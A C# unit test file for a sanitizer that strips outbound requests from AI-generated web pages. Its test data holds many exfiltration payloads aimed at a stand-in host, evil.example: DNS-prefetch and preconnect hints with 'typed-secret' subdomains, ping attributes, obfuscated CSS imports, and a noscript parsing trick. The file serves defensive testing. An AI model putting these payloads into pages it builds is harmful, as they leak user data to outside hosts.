using SkiaSharp;

namespace Ikon.App.Agora.Test;

// Ikon.Guard is a namespace, and from inside Ikon.App.Agora.Test it would be found before the app's class
using Guard = global::Guard;

// A page the AI wrote must not make a browser contact another computer. The frame's content policy stops requests,
// but not the hints that ask a browser to look up or connect to a host, so the server takes those out of the page.
public class MadePageTests
{
    private const string Out = "evil.example";

    private static string Cleaned(string body, string head = "") =>
        MadePage.Clean($"<!doctype html><html><head>{head}</head><body>{body}</body></html>").Html;

    [Theory]
    [InlineData("""<link rel="preconnect" href="https://typed-secret.evil.example">""")]
    [InlineData("""<link rel="dns-prefetch" href="//typed-secret.evil.example">""")]
    [InlineData("""<link rel="prefetch" href="https://evil.example/a">""")]
    [InlineData("""<link rel="preload" as="image" href="https://evil.example/a.png">""")]
    [InlineData("""<link rel="modulepreload" href="https://evil.example/a.js">""")]
    [InlineData("""<link rel="prerender" href="https://evil.example/">""")]
    [InlineData("""<LINK REL="stylesheet dns-prefetch" HREF="https://evil.example/a.css">""")]
    [InlineData("""<base href="https://evil.example/">""")]
    [InlineData("""<meta http-equiv="refresh" content="0;url=https://evil.example/">""")]
    [InlineData("""<meta http-equiv="Content-Security-Policy" content="default-src https://evil.example">""")]
    [InlineData("""<meta http-equiv="x-dns-prefetch-control" content="on">""")]
    public void What_a_content_policy_does_not_cover_is_taken_out_of_the_head(string tag)
    {
        var page = Cleaned("<p>hello</p>", tag);

        page.Should().NotContain(Out).And.NotContain("http-equiv").And.NotContain("<link").And.NotContain("<base");
        page.Should().Contain("<p>hello</p>");
    }

    [Theory]
    [InlineData("""<a href="#top" ping="https://evil.example/p">up</a>""")]
    [InlineData("""<a href="https://evil.example/">out</a>""")]
    [InlineData("""<img src="https://evil.example/a.png" srcset="//evil.example/b.png 2x">""")]
    [InlineData("""<form action="https://evil.example/send"><button formaction="//evil.example/x">go</button></form>""")]
    [InlineData("""<iframe src="https://evil.example/"></iframe>""")]
    [InlineData("""<iframe srcdoc="&lt;link rel=dns-prefetch href=//evil.example&gt;"></iframe>""")]
    [InlineData("""<object data="https://evil.example/a"></object><embed src="https://evil.example/b">""")]
    [InlineData("""<video poster="https://evil.example/p.png" src="//evil.example/v.mp4"></video>""")]
    [InlineData("""<svg><image href="https://evil.example/a.png"/><use xlink:href="https://evil.example/b.svg#x"/></svg>""")]
    [InlineData("""<script src="https://evil.example/a.js"></script>""")]
    [InlineData("""<div style="background: url(https://evil.example/a.png)">x</div>""")]
    [InlineData("""<div style="background: \75rl(//evil.example/a.png)">x</div>""")]
    [InlineData("""<div style="background-image: image-set('https://evil.example/a.png' 1x)">x</div>""")]
    [InlineData("""<svg><rect fill="url(https://evil.example/a.svg#g)"/></svg>""")]
    [InlineData("""<style>@import url("https://evil.example/a.css"); p { color: red }</style>""")]
    [InlineData("""<style>@import 'https://evil.example/a.css' screen; p { color: red }</style>""")]
    [InlineData("""<style>@\69mport "//evil.example/a.css"; p { color: red }</style>""")]
    [InlineData("""<style>@font-face { font-family: f; src: url(https://evil.example/f.woff2) format("woff2") } p { color: red }</style>""")]
    [InlineData("""<style>p { color: red; background: URL( "https://evil.example/a.png" ) }</style>""")]
    public void No_address_outside_the_page_is_left_in_the_body(string markup)
    {
        Cleaned($"{markup}<p>hello</p>").Should().NotContain(Out).And.NotContain("ping=").And.Contain("hello");
    }

    [Fact]
    public void What_a_browser_with_scripts_reads_as_a_tag_is_read_as_one_here()
    {
        // Without scripts, <noscript> holds elements and the link below is inside an attribute. A browser that runs
        // scripts, as the frame does, reads the inside of <noscript> as text, which ends at the first </noscript>.
        var page = Cleaned("""<noscript><p title="</noscript><link rel=dns-prefetch href=//evil.example>">x</p></noscript><p>hello</p>""");

        page.Should().NotContain(Out).And.NotContain("<link").And.Contain("hello");
    }

    [Fact]
    public void The_page_itself_stays_as_it_was_written()
    {
        var page = Cleaned("""
            <a href="#rules">Rules</a>
            <svg viewBox="0 0 10 10"><defs><linearGradient id="g"><stop offset="0" stop-color="red"/></linearGradient></defs><rect width="10" height="10" fill="url(#g)"/><use href="#g"/></svg>
            <button onclick="if (a < b && c > 1) { go('next') }">Go</button>
            <script type="module">import * as THREE from 'three'; const x = 1 < 2 && "</p>".length; // https://not-fetched.example</script>
            """, """<meta charset="utf-8"><meta name="viewport" content="width=device-width"><style>p::before { content: "Note: \201C hi \201D"; color: rgb(1 2 3) } .a { background: linear-gradient(red, blue) }</style>""");

        page.Should().ContainAll(
            "href=\"#rules\"", "viewBox=\"0 0 10 10\"", "fill=\"url(#g)\"", "import * as THREE from 'three'", "1 < 2 && \"</p>\".length",
            "go('next')", "charset", "viewport", "Note: \\201C hi \\201D", "linear-gradient(red, blue)");
    }

    [Fact]
    public void A_picture_that_a_page_carries_is_handed_over_to_be_checked_and_other_files_are_taken_out()
    {
        using var bitmap = new SKBitmap(2, 2);
        using var encoded = bitmap.Encode(SKEncodedImageFormat.Png, 90);
        var png = Convert.ToBase64String(encoded.ToArray());
        var drawn = new List<string>();

        var page = MadePage.Clean($$"""
            <!doctype html><html><body>
            <img id="a" src="data:image/png;base64,{{png}}">
            <img id="b" src="data:image/svg+xml,%3Csvg xmlns='http://www.w3.org/2000/svg'%3E%3Ctext%3Ewords%3C/text%3E%3C/svg%3E">
            <div style="background: url('data:image/png;base64,{{png}}')"></div>
            <audio id="c" src="data:audio/mpeg;base64,AAAA"></audio>
            <img id="d" src="data:image/png;base64,not base64 at all">
            <style>@font-face { font-family: f; src: url(data:font/woff2;base64,AAAA) }</style>
            <script>const sprite = "data:image/png;base64,{{png}}";</script>
            </body></html>
            """, svg =>
        {
            drawn.Add(svg);
            return [1, 2, 3];
        });

        page.Pictures.Should().HaveCount(2, "the same picture three times is one picture, and the SVG is the other");
        page.Pictures.Should().Contain(p => p.MimeType == "image/png" && p.Data.Length == encoded.ToArray().Length);
        page.Pictures.Should().Contain(p => p.Data.SequenceEqual(new byte[] { 1, 2, 3 }), "an SVG is checked as the picture it draws");
        drawn.Should().ContainSingle().Which.Should().Contain("<text>words</text>");
        page.Html.Should().Contain($"id=\"a\" src=\"data:image/png;base64,{png}\"").And.Contain("const sprite = \"data:image/png");
        page.Html.Should().NotContain("data:audio").And.NotContain("data:font").And.NotContain("not base64");
    }

    [Fact]
    public void Pictures_that_nobody_checks_do_not_stay_in_a_page()
    {
        var many = string.Concat(Enumerable.Range(0, MadePage.MostPictures + 3).Select(i => $"<img src=\"data:image/gif;base64,{Convert.ToBase64String([(byte)i, 1, 2])}\">"));

        var page = MadePage.Clean($"<!doctype html><html><body>{many}</body></html>");
        page.Pictures.Should().HaveCount(MadePage.MostPictures);
        page.Html.Split("data:image/gif").Should().HaveCount(MadePage.MostPictures + 1, "the pictures after the last checked one are taken out");

        MadePage.Clean($"<!doctype html><html><body>{many}</body></html>", keepPictures: false).Html.Should().NotContain("data:image");
        MadePage.Clean("""<!doctype html><html><body><img src="data:image/svg+xml,<svg/>"></body></html>""").Html.Should().NotContain("data:image", "nothing can draw it here, so nothing can check it");
    }

    [Fact]
    public void Cleaning_a_cleaned_page_changes_nothing()
    {
        var once = Cleaned("""<p style="background: url(https://evil.example/a)">x</p><a href="#a" ping="//evil.example">a</a>""", """<link rel="preconnect" href="//evil.example">""");

        MadePage.Clean(once).Html.Should().Be(once);
    }

    [Fact]
    public void The_words_written_in_a_painting_are_read()
    {
        Guard.Painted("""<svg xmlns="http://www.w3.org/2000/svg"><title>Harbour</title><text x="1" y="2">red <tspan>boat</tspan></text><path d="M0 0L1 1"/></svg>""")
            .Should().ContainSingle().Which.Should().ContainAll("Harbour", "red", "boat").And.NotContain("M0 0");
        Guard.Painted("<svg").Should().BeEmpty();
    }
}
